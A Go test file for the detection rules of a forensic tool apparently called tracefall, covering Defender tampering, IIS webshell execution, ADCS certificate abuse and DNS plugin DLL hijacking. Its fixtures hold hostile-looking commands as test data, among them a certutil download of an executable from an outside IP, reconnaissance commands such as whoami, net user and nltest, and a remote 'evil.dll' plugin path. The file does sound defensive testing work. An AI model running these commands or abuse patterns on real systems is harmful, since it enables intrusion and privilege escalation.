package detect

import (
	"reflect"
	"strings"
	"testing"
	"time"

	"tracefall/internal/attck"
	"tracefall/internal/model"
)

func TestDefenderTamperingRule(t *testing.T) {
	base := time.Date(2026, 4, 5, 10, 0, 0, 0, time.UTC)
	wd := `HKLM\SOFTWARE\Microsoft\Windows Defender\`
	mk := func(id string, eventID int, extra map[string]string, off time.Duration) model.Event {
		ex := map[string]string{
			"event_provider": "Microsoft-Windows-Windows Defender",
			"event_channel":  "Microsoft-Windows-Windows Defender/Operational",
		}
		for k, v := range extra {
			ex[k] = v
		}
		return model.Event{
			ID: id, CaseID: "c1", Host: "SRV01",
			Timestamp: base.Add(off), ArtifactType: model.ArtifactWindowsEventLog,
			EventType: model.EventAntimalwareConfigChange, EventID: eventID,
			Extra: ex,
		}
	}

	events := []model.Event{
		// 5001, 5010, 5012 -> high/high
		mk("d-5001", 5001, map[string]string{"action": "realtime_protection_disabled"}, 0),
		mk("d-5010", 5010, map[string]string{"action": "antispyware_scanning_disabled"}, time.Minute),
		mk("d-5012", 5012, map[string]string{"action": "antivirus_scanning_disabled"}, 2*time.Minute),
		// 5007 DisableRealtimeMonitoring = 0x1 -> high/high
		mk("d-5007-rtm", 5007, map[string]string{"new_value": wd + `Real-Time Protection\DisableRealtimeMonitoring = 0x1`}, 3*time.Minute),
		// 5007 broad path exclusion (C:\) -> high/medium
		mk("d-5007-broad-path", 5007, map[string]string{"new_value": wd + `Exclusions\Paths\C:\ = 0x0`}, 4*time.Minute),
		// 5007 high-risk extension exclusion (.exe) -> high/medium
		mk("d-5007-ext-exe", 5007, map[string]string{"new_value": wd + `Exclusions\Extensions\.exe = 0x0`}, 5*time.Minute),
		// 5007 high-risk process exclusion (powershell.exe) -> high/medium
		mk("d-5007-proc-ps", 5007, map[string]string{"new_value": wd + `Exclusions\Processes\powershell.exe = 0x0`}, 6*time.Minute),
		// 5007 narrow path exclusion -> medium/medium
		mk("d-5007-narrow-path", 5007, map[string]string{"new_value": wd + `Exclusions\Paths\C:\Program Files\AcmeApp\cache = 0x0`}, 7*time.Minute),
		// 5007 narrow extension exclusion (.bak) -> medium/medium
		mk("d-5007-narrow-ext", 5007, map[string]string{"new_value": wd + `Exclusions\Extensions\bak = 0x0`}, 8*time.Minute),

		// Negatives (anti-FP):
		// Benign signature update 5007
		mk("n-sig", 5007, map[string]string{"new_value": wd + `Signature Updates\AVSignatureVersion = 1.409.10.0`}, 10*time.Minute),
		// Re-enabling real-time protection (DisableRealtimeMonitoring = 0x0)
		mk("n-reenable", 5007, map[string]string{"new_value": wd + `Real-Time Protection\DisableRealtimeMonitoring = 0x0`}, 11*time.Minute),
		// Removing an exclusion (new_value is Default\...)
		mk("n-remove-excl", 5007, map[string]string{"old_value": wd + `Exclusions\Paths\C:\Temp = 0x0`, "new_value": `Default\Exclusions\Paths\C:\Temp = 0x0`}, 12*time.Minute),
		// Unrelated provider
		{
			ID: "n-prov", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(13 * time.Minute),
			ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventAntimalwareConfigChange, EventID: 5001,
			Extra: map[string]string{"event_provider": "OtherProvider", "event_channel": "Microsoft-Windows-Windows Defender/Operational"},
		},
		// 5004 feature configuration event (not tampering disable/exclusion)
		mk("n-5004", 5004, map[string]string{"feature_name": "Behavior Monitoring", "configuration": "1"}, 14*time.Minute),
	}

	r := defenderTamperingRule{}
	got := r.Evaluate(events)
	if len(got) != 9 {
		t.Fatalf("got %d findings, want 9: %+v", len(got), got)
	}

	wantLevels := map[string][2]string{
		"d-5001":             {model.SeverityHigh, model.ConfidenceHigh},
		"d-5010":             {model.SeverityHigh, model.ConfidenceHigh},
		"d-5012":             {model.SeverityHigh, model.ConfidenceHigh},
		"d-5007-rtm":         {model.SeverityHigh, model.ConfidenceHigh},
		"d-5007-broad-path":  {model.SeverityHigh, model.ConfidenceMedium},
		"d-5007-ext-exe":     {model.SeverityHigh, model.ConfidenceMedium},
		"d-5007-proc-ps":     {model.SeverityHigh, model.ConfidenceMedium},
		"d-5007-narrow-path": {model.SeverityMedium, model.ConfidenceMedium},
		"d-5007-narrow-ext":  {model.SeverityMedium, model.ConfidenceMedium},
	}
	for _, f := range got {
		id := f.SupportingEvents[0]
		want, ok := wantLevels[id]
		if !ok {
			t.Errorf("unexpected finding for %s: %+v", id, f)
			continue
		}
		if f.Severity != want[0] || f.Confidence != want[1] {
			t.Errorf("%s: got %s/%s, want %s/%s", id, f.Severity, f.Confidence, want[0], want[1])
		}
		if len(f.Techniques) != 1 || f.Techniques[0] != "T1562.001" {
			t.Errorf("%s: techniques = %v, want [T1562.001]", id, f.Techniques)
		}
	}
}

func TestIISWebshellExecutionRule(t *testing.T) {
	base := time.Date(2026, 4, 5, 11, 0, 0, 0, time.UTC)
	mk := func(id, artifact, parent, child, cmd string, off time.Duration) model.Event {
		return model.Event{
			ID: id, CaseID: "c1", Host: "WEB01", User: `IIS APPPOOL\DefaultAppPool`,
			Timestamp: base.Add(off), ArtifactType: artifact,
			EventType:         model.EventProcessCreate,
			ParentProcessName: parent,
			ProcessName:       child,
			CommandLine:       cmd,
		}
	}

	events := []model.Event{
		// Positives:
		mk("p-cmd", model.ArtifactWindowsEventLog, `C:\Windows\System32\inetsrv\w3wp.exe`, "cmd.exe", `cmd.exe /c whoami`, 0),
		mk("p-ps", model.ArtifactWindowsEventLog, "W3WP.EXE", "powershell.exe", `powershell -nop -c "Get-Process"`, time.Minute),
		mk("p-whoami", model.ArtifactWindowsEventLog, "w3wp.exe", "whoami.exe", `whoami /all`, 2*time.Minute),
		mk("p-certutil", model.ArtifactWindowsEventLog, "w3wp.exe", "certutil.exe", `certutil -urlcache -f http://203.0.113.5/a.exe C:\Windows\Temp\a.exe`, 3*time.Minute),
		mk("p-mem", model.ArtifactMemoryAnalysis, "w3wp.exe", "nltest.exe", `nltest /domain_trusts`, 4*time.Minute),
		mk("p-tomcat", model.ArtifactWindowsEventLog, "tomcat9.exe", "cmd.exe", `cmd.exe /c net user`, 5*time.Minute),

		// Negatives (anti-FP):
		mk("n-csc", model.ArtifactWindowsEventLog, "w3wp.exe", "csc.exe", `csc.exe /noconfig @temp.cmdline`, 10*time.Minute),
		mk("n-cvtres", model.ArtifactWindowsEventLog, "w3wp.exe", "cvtres.exe", `cvtres.exe /machine:x64`, 11*time.Minute),
		mk("n-conhost", model.ArtifactWindowsEventLog, "w3wp.exe", "conhost.exe", `conhost.exe 0xffffffff -ForceV1`, 12*time.Minute),
		mk("n-explorer", model.ArtifactWindowsEventLog, "explorer.exe", "cmd.exe", `cmd.exe`, 13*time.Minute),
	}

	r := iisWebshellExecutionRule{}
	got := r.Evaluate(events)
	if len(got) != 6 {
		t.Fatalf("got %d findings, want 6: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh {
			t.Errorf("%s severity = %s, want high", f.SupportingEvents[0], f.Severity)
		}
		if len(f.Techniques) != 1 || f.Techniques[0] != "T1505.003" {
			t.Errorf("%s techniques = %v, want [T1505.003]", f.SupportingEvents[0], f.Techniques)
		}
		wantConf := model.ConfidenceHigh
		if f.SupportingEvents[0] == "p-mem" {
			wantConf = model.ConfidenceMedium
		}
		if f.Confidence != wantConf {
			t.Errorf("%s confidence = %s, want %s", f.SupportingEvents[0], f.Confidence, wantConf)
		}
	}
}

func TestADCSCertificateAbuseRule(t *testing.T) {
	base := time.Date(2026, 4, 5, 12, 0, 0, 0, time.UTC)
	mk := func(id string, eventID int, attrs string, off time.Duration) model.Event {
		return model.Event{
			ID: id, CaseID: "c1", Host: "CA01", User: `CORP\lowpriv`,
			Timestamp: base.Add(off), ArtifactType: model.ArtifactWindowsEventLog,
			EventType: model.EventCertificateService, EventID: eventID,
			Extra: map[string]string{
				"request_id": id,
				"requester":  `CORP\lowpriv`,
				"template":   "VulnESC1",
				"attributes": attrs,
			},
		}
	}

	events := []model.Event{
		// 4886 with explicit UPN SAN -> high/medium
		mk("a-4886-upn", 4886, "san:upn=administrator@corp.local\r\nCertificateTemplate:VulnESC1", 0),
		// 4887 approved with explicit DNS SAN -> high/high
		mk("a-4887-dns", 4887, "CertificateTemplate:VulnESC1\nsan:dns=dc01.corp.local&upn=admin@corp.local", time.Minute),
		// Negatives (anti-FP):
		// Normal request without SAN override
		mk("n-normal", 4886, "CertificateTemplate:User\r\nccm:wkstn01.corp.local", 2*time.Minute),
		// Denied request (4888) even with SAN
		mk("n-denied", 4888, "san:upn=administrator@corp.local", 3*time.Minute),
		// SAN with email only (not upn= or dns=)
		mk("n-email-only", 4886, "san:email=alice@corp.local", 4*time.Minute),
		// Empty SAN
		mk("n-empty-san", 4886, "san:", 5*time.Minute),
	}

	r := adcsCertificateAbuseRule{}
	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2: %+v", len(got), got)
	}
	if got[0].SupportingEvents[0] != "a-4886-upn" || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceMedium || got[0].Techniques[0] != "T1649" {
		t.Errorf("4886 finding unexpected: %+v", got[0])
	}
	if got[1].SupportingEvents[0] != "a-4887-dns" || got[1].Severity != model.SeverityHigh || got[1].Confidence != model.ConfidenceHigh || got[1].Techniques[0] != "T1649" {
		t.Errorf("4887 finding unexpected: %+v", got[1])
	}
}

func TestDNSServerPluginTamperingRule(t *testing.T) {
	base := time.Date(2026, 4, 5, 13, 0, 0, 0, time.UTC)
	mk := func(id string, eventID int, setting, oldVal, newVal string, off time.Duration) model.Event {
		return model.Event{
			ID: id, CaseID: "c1", Host: "DC01", User: `CORP\dnsadmin`,
			Timestamp: base.Add(off), ArtifactType: model.ArtifactWindowsEventLog,
			EventType: model.EventDNSServerAudit, EventID: eventID,
			Extra: map[string]string{
				"setting_name": setting,
				"old_value":    oldVal,
				"new_value":    newVal,
			},
		}
	}

	events := []model.Event{
		// 541 setting ServerLevelPluginDll -> high/high
		mk("p-541", 541, "ServerLevelPluginDll", "", `\\203.0.113.40\share\dnsplugin.dll`, 0),
		// 561 setting ServerLevelPluginDll without NewValue -> high/medium
		mk("p-561-noval", 561, "ServerLevelPluginDll", "", "", time.Minute),
		// Negatives (anti-FP):
		mk("n-routine", 541, "RecursionTimeout", "8", "15", 2*time.Minute),
		mk("n-zone", 561, "AllowUpdate", "2", "1", 3*time.Minute),
		mk("n-cleared", 541, "ServerLevelPluginDll", `C:\old.dll`, "", 4*time.Minute),
		// 515 record added should not trigger plugin tampering
		mk("n-515", 515, "ServerLevelPluginDll", "", `C:\x.dll`, 5*time.Minute),
	}

	r := dnsServerPluginTamperingRule{}
	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2: %+v", len(got), got)
	}
	if got[0].SupportingEvents[0] != "p-541" || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh || got[0].Techniques[0] != "T1574" {
		t.Errorf("541 finding unexpected: %+v", got[0])
	}
	if got[1].SupportingEvents[0] != "p-561-noval" || got[1].Severity != model.SeverityHigh || got[1].Confidence != model.ConfidenceMedium || got[1].Techniques[0] != "T1574" {
		t.Errorf("561 finding unexpected: %+v", got[1])
	}
}

func TestWinServerEnterpriseRules_InputsParityCatalogAndATTCK(t *testing.T) {
	base := time.Date(2026, 4, 6, 9, 0, 0, 0, time.UTC)
	events := []model.Event{
		{
			ID: "e-def", CaseID: "c1", Host: "SRV01", Timestamp: base,
			ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventAntimalwareConfigChange, EventID: 5007,
			Extra: map[string]string{
				"event_provider": "Microsoft-Windows-Windows Defender",
				"event_channel":  "Microsoft-Windows-Windows Defender/Operational",
				"new_value":      `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp --password=FakeSecret123! = 0x0`,
			},
		},
		{
			ID: "e-iis", CaseID: "c1", Host: "WEB01", User: "IIS", Timestamp: base.Add(time.Minute),
			ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventProcessCreate,
			ParentProcessName: "w3wp.exe", ProcessName: "cmd.exe",
			CommandLine: "cmd.exe /c net user alice FakeSecret123!",
		},
		{
			ID: "e-adcs", CaseID: "c1", Host: "CA01", User: `CORP\alice`, Timestamp: base.Add(2 * time.Minute),
			ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventCertificateService, EventID: 4887,
			Extra: map[string]string{
				"request_id": "77",
				"requester":  `CORP\alice`,
				"template":   "ESC1Template",
				"attributes": "san:upn=administrator@corp.local\npassword=FakeSecret123!",
			},
		},
		{
			ID: "e-dns", CaseID: "c1", Host: "DC01", User: `CORP\dnsadmin`, Timestamp: base.Add(3 * time.Minute),
			ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventDNSServerAudit, EventID: 541,
			Extra: map[string]string{
				"setting_name": "ServerLevelPluginDll",
				"new_value":    `\\203.0.113.10\share\evil.dll --password=FakeSecret123!`,
			},
		},
		// Decoy
		{ID: "decoy", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(4 * time.Minute), EventType: model.EventDNSQuery, NetworkDest: "example.com"},
	}

	rank := map[string]int{model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4}
	confRank := map[string]int{model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3}

	src := model.SliceSource(events)
	for _, r := range windowsServerEnterpriseRules() {
		in, ok := r.(interface{ Inputs() model.EventFilter })
		if !ok {
			t.Fatalf("rule %s does not implement Inputs() model.EventFilter", r.ID())
		}
		filtered, err := src.Load(in.Inputs())
		if err != nil {
			t.Fatal(err)
		}
		fullOut := withoutCreatedAt(r.Evaluate(events))
		filteredOut := withoutCreatedAt(r.Evaluate(filtered))
		if len(fullOut) == 0 {
			t.Errorf("rule %s produced 0 findings on fixture set", r.ID())
		}
		if !reflect.DeepEqual(fullOut, filteredOut) {
			t.Errorf("rule %s: Inputs() filter findings differ from full set", r.ID())
		}

		rev := make([]model.Event, len(events))
		for i := range events {
			rev[i] = events[len(events)-1-i]
		}
		if !reflect.DeepEqual(fullOut, withoutCreatedAt(r.Evaluate(rev))) {
			t.Errorf("rule %s: findings depend on input order", r.ID())
		}

		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("rule %s missing from catalog", r.ID())
		}
		for _, f := range fullOut {
			if rank[f.Severity] < rank[doc.BaseSeverity] || rank[f.Severity] > rank[doc.MaxSeverity] {
				t.Errorf("%s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("%s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
			for _, tid := range f.Techniques {
				if _, found := attck.Lookup(tid); !found {
					t.Errorf("%s references unregistered ATT&CK technique %q", r.ID(), tid)
				}
			}
			if strings.Contains(f.Title+f.Description, "FakeSecret123!") {
				t.Errorf("%s leaked secret into finding text", r.ID())
			}
		}
	}
}
